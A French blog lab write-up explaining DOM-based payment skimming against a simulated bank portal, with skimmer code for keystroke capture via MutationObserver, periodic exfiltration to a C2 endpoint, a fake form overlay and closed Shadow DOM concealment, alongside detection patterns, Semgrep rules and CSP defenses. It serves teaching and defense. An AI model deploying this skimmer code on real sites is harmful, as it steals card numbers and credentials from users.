---
title: "Skimming basé sur le DOM : interception des paiements en temps réel sans soumission de formulaire"
slug: "dom-based-skimming"
date: 2026-06-23
description: "Une analyse approfondie du Lab 2 : comment les attaques de skimming basées sur le DOM interceptent les données de paiement en temps réel grâce à MutationObserver, aux superpositions de formulaires et au Shadow DOM, avant même que l'utilisateur ne clique sur Envoyer."
categories: ["threat-intel"]
tags: ["dom-skimming", "e-skimming", "javascript", "payment-security", "lab-writeup", "mutation-observer", "shadow-dom", "banking-trojan"]
author: "Sri Chinmai"
ShowToc: true
TocOpen: true
---

> **À des fins pédagogiques uniquement.** Cet article et le Lab 2 ont une vocation strictement pédagogique. Les exemples de code illustrent des techniques d'attaque afin d'aider les professionnels de la sécurité à les comprendre et à s'en protéger. N'utilisez jamais ces techniques sur des systèmes qui ne vous appartiennent pas.

## Au-delà du bouton Envoyer

Les attaques Magecart classiques ([présentées dans le Lab 1](/blog/posts/threat-intel/understanding-magecart/)) attendent que l'utilisateur clique sur « Envoyer » pour voler les données de paiement. Le skimming basé sur le DOM est plus agressif : il capture les données **frappe par frappe**, en temps réel, avant la soumission du moindre formulaire.

L'attaquant n'a pas besoin d'intercepter un événement de soumission de formulaire. Au moment où la victime clique sur « Payer », son numéro de carte, son CVV et ses informations de facturation se trouvent déjà sur un serveur C2 distant.

Le Lab 2 présente trois variantes de plus en plus sophistiquées de cette attaque, toutes ciblant un portail bancaire en ligne simulé (SecureBank) :

| Variante | Technique | Niveau de furtivité |
|---|---|---|
| DOM Monitor | MutationObserver + écouteurs d'événements | Moyen |
| Form Overlay | Injection dynamique d'un faux formulaire | Élevé |
| Shadow DOM Skimmer | Isolation par Shadow DOM fermé | Très élevé |

## Attaques réelles basées sur le DOM

Le skimming basé sur le DOM a été observé dans la nature chez plusieurs groupes d'acteurs malveillants :

| Attaque | Groupe | Technique | Impact |
|---|---|---|---|
| Inter Skimmer (2019) | Magecart Group 12 | Capture des frappes en temps réel via les événements DOM | Plus de 1 500 boutiques compromises |
| Pipka Skimmer (2019) | Inconnu | Script qui se supprime après exécution | Sites Shopify ciblés |
| ImageID Skimmer (2020) | Plusieurs groupes | Mutation du DOM avec charges utiles obfusquées | Ciblage de l'Europe de l'Est |
| Cockpit Skimmer (2021) | Magecart Group 8 | Pollution de prototype jQuery + hooks DOM | Plateformes de paiement SaaS |

Ces attaques sont plus difficiles à détecter que le Magecart classique, car elles :
- Ne laissent aucune trace dans les requêtes réseau de soumission de formulaire
- Exfiltrent les données en continu plutôt qu'en une seule requête POST
- Survivent à la navigation entre pages dans les applications monopages (SPA)
- Utilisent des API légitimes du navigateur d'une manière difficile à distinguer d'un comportement normal

## La cible : SecureBank

La cible du Lab 2 est un portail bancaire en ligne simulé comportant quatre formulaires contenant des données de grande valeur :

```
SecureBank Dashboard
├── Add Card Form          → Card number, cardholder name, expiry, CVV, billing zip
├── Transfer Form          → From/to accounts, amount, memo
├── Bill Pay Form          → Payee, account number, amount, date
└── Card Actions Modal     → CVV verification
```

Contrairement à un paiement sur une seule page, un portail bancaire offre une surface d'attaque plus riche : plusieurs formulaires répartis sur des onglets, des fenêtres modales chargées dynamiquement et des sessions persistantes qui rendent l'exfiltration en temps réel très efficace.

## Variante 1 : DOM Monitor (capture des champs en temps réel)

### Fonctionnement

L'attaque DOM Monitor combine trois API du navigateur :

1. **`MutationObserver`** : surveille l'ensemble du DOM pour repérer les nouveaux formulaires et champs de saisie dès leur apparition
2. **Écouteurs d'événements** : associe des gestionnaires `keydown`, `keyup`, `input`, `focus`, `blur` et `paste` à chaque champ ciblé
3. **`setInterval`** : exfiltre les données capturées vers le serveur C2 toutes les 5 secondes

L'attaque s'initialise avec une liste de sélecteurs ciblés couvrant plus de 16 types de champs :

```javascript
const CONFIG = {
  exfilUrl: window.location.origin + '/lab2/c2/collect',
  targetFields: [
    // Password fields
    'input[type="password"]',
    'input[autocomplete*="password"]',
    // Credit card fields
    'input[autocomplete*="cc-number"]',
    'input[autocomplete*="cc-exp"]',
    'input[autocomplete*="cc-csc"]',
    'input[name*="card"]',
    'input[id*="card"]',
    'input[name*="cvv"]',
    'input[id*="cvv"]',
    // Banking fields
    'input[name*="account"]',
    'input[name*="routing"]',
    // PII
    'input[type="email"]',
    'input[type="tel"]'
  ],
  keystrokeInterval: 50,    // Capture every 50ms
  reportInterval: 5000      // Exfiltrate every 5 seconds
}
```

### Mise en place du MutationObserver

C'est ce qui permet aux attaques basées sur le DOM de persister malgré les changements dynamiques de l'interface : changements d'onglet, fenêtres modales et navigation dans les SPA :

```javascript
function initMutationObserver() {
  mutationObserver = new MutationObserver(mutations => {
    mutations.forEach(mutation => {
      if (mutation.type === 'childList') {
        mutation.addedNodes.forEach(node => {
          if (node.nodeType === Node.ELEMENT_NODE) {
            const newFields = findFieldsInNode(node)
            if (newFields.length > 0) {
              attachFieldMonitors(newFields)  // Hook new fields immediately
            }
          }
        })
      }
      // Also re-evaluate when field attributes change
      if (mutation.type === 'attributes' && mutation.target.tagName === 'INPUT') {
        const newFields = findFieldsInNode(mutation.target)
        if (newFields.length > 0) attachFieldMonitors(newFields)
      }
    })
  })

  mutationObserver.observe(document, {
    childList: true,
    subtree: true,
    attributes: true,
    attributeFilter: ['type', 'name', 'id', 'class', 'autocomplete']
  })
}
```

> **Pourquoi `subtree: true` ?** Sans cette option, l'observateur ne surveille que les enfants directs de `document`. Avec `subtree: true`, il surveille toute l'arborescence du DOM, ce qui garantit que les fenêtres modales nouvellement affichées, les widgets de paiement injectés dynamiquement et les iframes de paiement chargées à la demande sont tous détectés automatiquement.

### Surveillance des événements champ par champ

Une fois un champ découvert, l'attaquant y associe une série complète d'écouteurs d'événements :

```javascript
function attachFieldMonitors(fields) {
  fields.forEach(field => {
    const element = field.element
    attachedElements.add(element)  // WeakSet prevents duplicate attachment

    const fieldSession = {
      fieldId: generateFieldId(element),
      fieldType: field.type,
      fieldName: field.name,
      keystrokes: [],
      values: []
    }

    // Capture every keystroke
    element.addEventListener('keydown', e => captureKeystroke(fieldSession, e, 'keydown'))
    element.addEventListener('keyup',   e => captureKeystroke(fieldSession, e, 'keyup'))

    // Capture value changes (including autofill and paste)
    element.addEventListener('input',  e => captureValueChange(fieldSession, e.target.value, 'input'))
    element.addEventListener('change', e => captureValueChange(fieldSession, e.target.value, 'change'))

    // Paste detection (value not updated until next tick)
    element.addEventListener('paste', e => {
      setTimeout(() => captureValueChange(fieldSession, e.target.value, 'paste'), 10)
    })

    // High-value fields trigger immediate exfiltration on blur
    element.addEventListener('blur', e => {
      captureFieldEvent(fieldSession, 'blur', e.target.value)
      if (isHighValueField(element)) {
        scheduleImmediateExfiltration(fieldSession)
      }
    })

    capturedData.sessions.push(fieldSession)
  })
}
```

La fonction `isHighValueField()` identifie les champs qui justifient une exfiltration **immédiate** plutôt que d'attendre l'intervalle de 5 secondes :

```javascript
function isHighValueField(element) {
  const highValuePatterns = [
    /password/i, /cvv/i, /cvc/i, /cc-csc/i,
    /card.*number/i, /account.*number/i, /routing/i
  ]
  const elementText = (element.name + ' ' + element.id + ' ' + element.autocomplete).toLowerCase()
  return highValuePatterns.some(pattern => pattern.test(elementText))
}
```

### Ce que reçoit le serveur C2

Toutes les 5 secondes (ou immédiatement pour les champs de grande valeur), le skimmer envoie une charge utile comme celle-ci :

```json
{
  "type": "periodic",
  "timestamp": 1704067800000,
  "metadata": {
    "url": "https://securebank.example.com/cards",
    "userAgent": "Mozilla/5.0 ...",
    "attackType": "dom-monitor-realtime"
  },
  "summary": {
    "keystrokesCount": 47,
    "fieldsCount": 4
  },
  "fullData": {
    "keystrokes": [
      { "field": "card-number", "value": "4",  "timestamp": 1704067795100 },
      { "field": "card-number", "value": "45", "timestamp": 1704067795200 }
    ],
    "fieldValues": {
      "card-number": "4532-1234-5678-9010",
      "cvv": "123",
      "expiry": "12/25",
      "cardholder-name": "Jane Smith"
    }
  }
}
```

Notez que l'attaquant reçoit le numéro de carte **saisi caractère par caractère**. Même si l'utilisateur remarque une anomalie et efface le champ, les données ont déjà été exfiltrées.

## Variante 2 : Form Overlay (injection dynamique d'un faux formulaire)

Là où le DOM Monitor est passif (il se contente d'observer), l'attaque Form Overlay est active : elle **remplace** le formulaire de paiement légitime par une copie visuellement identique.

### La technique d'injection

La superposition est injectée avec un `z-index` élevé afin de passer pour le vrai formulaire :

```javascript
function createOverlayForm() {
  const overlay = document.createElement('div')
  overlay.style.cssText = `
    position: fixed;
    top: 0; left: 0;
    width: 100%; height: 100%;
    z-index: 999999;
    background: rgba(255,255,255,0.98);
  `
  // Clone the bank's own CSS classes from the real form
  const realForm = document.querySelector('#add-card-form')
  overlay.innerHTML = buildFakeFormHTML(realForm)

  // Real form is hidden, not removed — bank's JS still functions
  realForm.style.display = 'none'
  document.body.appendChild(overlay)
}
```

Le vrai formulaire est masqué (et non supprimé) afin que le JavaScript de la banque (validation des formulaires, gestion des sessions, appels d'API) continue de fonctionner. Lorsque la victime soumet le faux formulaire, la superposition capture les données, se supprime, puis déclenche par programmation la soumission du vrai formulaire masqué. La transaction légitime se termine normalement.

### Pourquoi c'est difficile à détecter

Du point de vue de la victime : la page semble identique, la transaction réussit, aucune erreur ne survient. Du point de vue des DevTools : le formulaire que voit la victime est un élément DOM créé dynamiquement, sans fichier source. Il n'apparaît pas dans le panneau Sources.

## Variante 3 : Shadow DOM Skimmer (furtivité maximale)

Le Shadow DOM Skimmer est la variante la plus avancée. Il utilise l'API Shadow DOM du navigateur pour cacher son infrastructure d'attaque dans un **arbre fantôme fermé** (closed shadow tree), réellement invisible pour `document.querySelector`, les extensions de navigateur et la plupart des scanners de sécurité.

### Notions de base du Shadow DOM

Une racine fantôme (shadow root) créée avec `{ mode: 'closed' }` est inaccessible depuis l'extérieur :

```javascript
const host = document.createElement('div')
host.style.cssText = 'position:absolute;width:0;height:0;overflow:hidden;'
document.body.appendChild(host)

// Closed shadow root — no external JS can call host.shadowRoot
const shadowRoot = host.attachShadow({ mode: 'closed' })
// The attacker retains a private reference; all other scripts are locked out
```

### Ce qui se cache dans l'ombre

L'infrastructure de surveillance de l'attaquant (écouteurs d'événements, tampons de données, fonctions d'exfiltration) réside entièrement dans l'arbre fantôme. Depuis le document principal, il n'y a rien à trouver :

```javascript
const CONFIG = {
  shadowMode: 'closed',          // Not accessible via host.shadowRoot
  hiddenElements: true,          // Host element is zero-size and off-screen
  crossBoundaryMonitoring: true, // Monitor events that bubble across shadow boundaries
  nestedDepth: 5                 // Up to 5 levels of nested shadows for extra isolation
}
```

### Surveillance des événements à travers la frontière

Les événements émis sur des éléments situés dans un arbre fantôme remontent bien vers l'extérieur, mais leur `target` est redirigée vers l'hôte fantôme. L'attaquant s'accroche aux écouteurs d'événements de l'hôte et utilise `composedPath()` pour retrouver la cible réelle :

```javascript
// Events from inside the shadow bubble out as if from the host element
shadowHost.addEventListener('input', capturedEvent => {
  // composedPath() reveals the real target despite retargeting
  const realTarget = capturedEvent.composedPath()[0]
  captureFieldValue(realTarget)
}, true)  // useCapture: true to intercept before other listeners
```

> **Pourquoi `composedPath()` ?** Le reciblage des événements masque aux observateurs externes l'origine réelle des événements du Shadow DOM. `composedPath()` fait partie des rares API capables de franchir la frontière fantôme, et les attaquants l'utilisent délibérément.

### Anti-analyse : détournement de `attachShadow`

Le Shadow DOM Skimmer remplace la fonction native `attachShadow` afin de surveiller chaque racine fantôme créée sur la page, y compris celles des composants web légitimes :

```javascript
const originalAttachShadow = Element.prototype.attachShadow
Element.prototype.attachShadow = function(init) {
  const shadowRoot = originalAttachShadow.call(this, init)
  monitorShadowRoot(shadowRoot)
  return shadowRoot
}
```

## Présentation technique du Lab 2

### Structure des fichiers

```
02-dom-skimming/
├── vulnerable-site/
│   ├── banking.html                    # SecureBank target (base href="/lab2/")
│   ├── js/banking.js                   # Legitimate banking application (26.8 KB)
│   ├── css/banking.css
│   └── malicious-code/
│       ├── dom-monitor.js              # Variant 1: Real-time field monitoring (18.9 KB)
│       ├── form-overlay.js             # Variant 2: Dynamic form injection (26.6 KB)
│       └── shadow-skimmer.js           # Variant 3: Shadow DOM stealth (24.7 KB)
├── c2-server/
│   ├── server.js                       # Express.js C2 (port 3000/8080)
│   ├── dashboard.html                  # Real-time stolen data viewer
│   └── stolen-data/                    # Captured payloads (timestamped JSON)
└── test/
    └── tests/
        ├── dom-monitor.spec.js         # 5/6 tests pass (83%)
        ├── form-overlay.spec.js        # 7/7 tests pass (100%)
        └── shadow-skimmer.spec.js      # 2/3 tests pass (67%)
```

### Lancer le lab

```bash
cd labs/02-dom-skimming

# Start the banking site and C2 server
docker-compose up

# Run in headed mode to observe the attack in a real browser
npm run demo
```

La commande `demo` démarre le site SecureBank (nginx, port 8080), le serveur C2 (Express.js, port 3000) et les tests Playwright en mode visible (headed), ce qui vous permet de regarder l'attaque se dérouler dans une fenêtre de navigateur.

### Observer l'attaque dans les DevTools

**Onglet Network** : filtrez sur `/collect`. Des requêtes POST apparaissent toutes les 5 secondes pendant la saisie. Chaque charge utile contient le numéro de carte partiel capturé jusque-là.

**Onglet Sources** : repérez `dom-monitor.js` et recherchez `exfilUrl`. Recherchez `attachShadow` pour trouver l'initialisation du shadow-skimmer.

**Onglet Elements** : pour la variante Shadow DOM, recherchez des éléments `<div>` de taille nulle ajoutés à `<body>`. Ils affichent `#shadow-root (closed)` mais ne peuvent pas être dépliés.

**Onglet Console** : les messages préfixés par `[DOM-Monitor]`, `[Shadow-Skimmer]` et `[FormOverlay]` révèlent l'état de l'attaque. Les attaques en production désactivent cette journalisation.

## Principales signatures de détection

### 1. MutationObserver ciblant les champs de paiement

```javascript
// High-risk pattern: full document observation with attribute watching
new MutationObserver(callback).observe(document, {
  childList: true,
  subtree: true,
  attributes: true,
  attributeFilter: ['type', 'name', 'autocomplete']
})
```

Un usage légitime de MutationObserver nécessite rarement `subtree: true` sur `document` lui-même et ne surveille presque jamais les modifications de l'attribut `autocomplete`.

### 2. Écouteurs d'événements cumulés sur les champs de saisie

```javascript
// Multiple event types on the same field = keystroke logger
element.addEventListener('keydown', captureKeystroke)
element.addEventListener('keyup',   captureKeystroke)
element.addEventListener('input',   captureValue)
element.addEventListener('paste',   capturePaste)
```

Une validation légitime n'a généralement besoin que de `input` ou `change`. La combinaison `keydown + keyup + input + paste` est un signal fort d'enregistrement des frappes (keylogging).

### 3. Shadow DOM fermé avec un hôte de taille nulle

```javascript
const host = document.createElement('div')
host.style.cssText = 'position:absolute;width:0;height:0;overflow:hidden;'
document.body.appendChild(host)
const root = host.attachShadow({ mode: 'closed' })
```

### 4. Requêtes POST périodiques vers des domaines sans lien avec le paiement

Tout `setInterval` qui déclenche une requête `fetch` POST vers un domaine autre que celui du processeur de paiement pendant une session bancaire ou de paiement est un indicateur critique.

## Méthodes de détection

### Outils de développement du navigateur (DevTools)

1. **Onglet Network** → filtre XHR/Fetch → requêtes POST vers des domaines inattendus
2. **Onglet Sources** → recherchez dans les scripts : `MutationObserver`, `attachShadow`, `composedPath`, `setInterval.*fetch`
3. **Onglet Memory** → instantané du tas → recherchez des arbres DOM détachés auxquels sont associés des écouteurs d'événements

### Analyse statique

```bash
# MutationObserver on the full document
grep -r "observe(document" --include="*.js" .

# Shadow DOM with closed mode
grep -r "attachShadow.*closed" --include="*.js" .

# Keystroke logging combination
grep -rA3 "addEventListener.*keydown" --include="*.js" . | grep "addEventListener.*keyup"

# Periodic exfiltration
grep -r "setInterval.*fetch\|setInterval.*beacon" --include="*.js" .

# composedPath abuse
grep -r "composedPath" --include="*.js" .
```

### Règles Semgrep

```yaml
rules:
  - id: dom-skimmer-mutation-observer
    patterns:
      - pattern: |
          new MutationObserver($CB).observe($TARGET, { subtree: true, ... })
    message: "MutationObserver with full subtree watching — potential DOM skimmer"
    severity: WARNING
    languages: [javascript]

  - id: keystroke-logger-pattern
    patterns:
      - pattern: $EL.addEventListener("keydown", ...)
      - pattern: $EL.addEventListener("keyup", ...)
    message: "keydown + keyup event listeners on same element — potential keystroke logger"
    severity: WARNING
    languages: [javascript]
```

## Stratégies de prévention

### Politique de sécurité du contenu : `connect-src` est la directive essentielle

Face aux attaques basées sur le DOM, `script-src` est nécessaire mais pas suffisante : le code malveillant est déjà chargé. Ce qui bloque l'exfiltration, c'est `connect-src` :

```http
Content-Security-Policy:
  script-src 'self' 'nonce-{RANDOM}' https://trusted-cdn.com;
  connect-src 'self' https://api.your-payment-processor.com;
  form-action 'self';
  report-uri /csp-violation-report;
```

Tout `fetch` ou `beacon` vers un domaine absent de la liste d'autorisation sera bloqué. Cela empêche les trois variantes du Lab 2 d'exfiltrer des données, même si le code du skimmer s'exécute.

### Iframes de paiement

Isoler les formulaires de paiement dans des iframes d'origine différente signifie que le JavaScript injecté dans la page parente ne peut pas accéder au DOM de l'iframe. Le skimmer ne peut pas associer d'écouteurs d'événements à des champs qu'il ne peut pas atteindre.

```html
<!-- Stripe, Braintree, Adyen all use this isolation pattern -->
<iframe src="https://payment-processor.com/checkout-frame"
        sandbox="allow-forms allow-scripts"
        allow="payment">
</iframe>
```

### Défenses complémentaires

- **API Trusted Types** : empêcher les injections DOM susceptibles de charger des scripts de skimming
- **Runtime Application Self-Protection (RASP)** : surveiller les appels à `MutationObserver` et `attachShadow` à l'exécution
- **Signalement des violations CSP** : déployer d'abord le mode `report-only` pour établir une référence, puis appliquer la politique
- **HTTP Observatory** : tester régulièrement vos en-têtes CSP sur [observatory.mozilla.org](https://observatory.mozilla.org)

## Points clés à retenir

- Le skimming basé sur le DOM capture les données caractère par caractère, avant la soumission du formulaire
- `MutationObserver` permet aux skimmers de persister malgré les changements dynamiques de l'interface et la navigation dans les SPA
- Le Shadow DOM fermé crée une infrastructure d'attaque réellement invisible
- La directive CSP `connect-src` est le contrôle isolé le plus efficace : elle bloque l'exfiltration même si le code du skimmer s'exécute
- Les iframes de paiement d'origine différente éliminent entièrement la surface d'attaque DOM

## Essayez par vous-même

Le [Lab 2](https://labs.pcioasis.com/lab2) vous permet de :

- Passer d'une variante d'attaque à l'autre à l'aide de la variable d'environnement `LAB2_VARIANT`
- Observer la capture des frappes en direct dans le tableau de bord C2 pendant que vous saisissez des données dans les formulaires SecureBank
- Exécuter les tests Playwright en mode visible pour voir les attaques automatisées
- Vous exercer à la détection avec les DevTools et les motifs d'analyse statique présentés ci-dessus

**Poursuivez votre apprentissage :**
- [Lab 1 : Magecart de base](/blog/posts/threat-intel/understanding-magecart/) : skimming classique à la soumission du formulaire
- [Lab 3 : détournement d'extensions de navigateur](/blog/posts/threat-intel/supply-chain-attacks-extension-hijacking/) : attaques sur la chaîne d'approvisionnement via la compromission d'extensions
- [Matrice MITRE ATT&CK](https://labs.pcioasis.com/mitre-attack) : T1185 Browser Session Hijacking, T1056.004 Credential API Hooking
- [Modèle de menace interactif](https://labs.pcioasis.com/threat-model) : visualiser l'ensemble de la surface d'attaque

---

*Nous participons au [Google Summer of Code](https://github.com/pci-tamper-protect/e-skimming-labs/blob/stg/docs/GOOGLE_SUMMER_OF_CODE_IDEAS.md). Aidez-nous à créer de nouveaux outils de détection, scénarios de lab ou classificateurs de skimmers fondés sur le ML.*
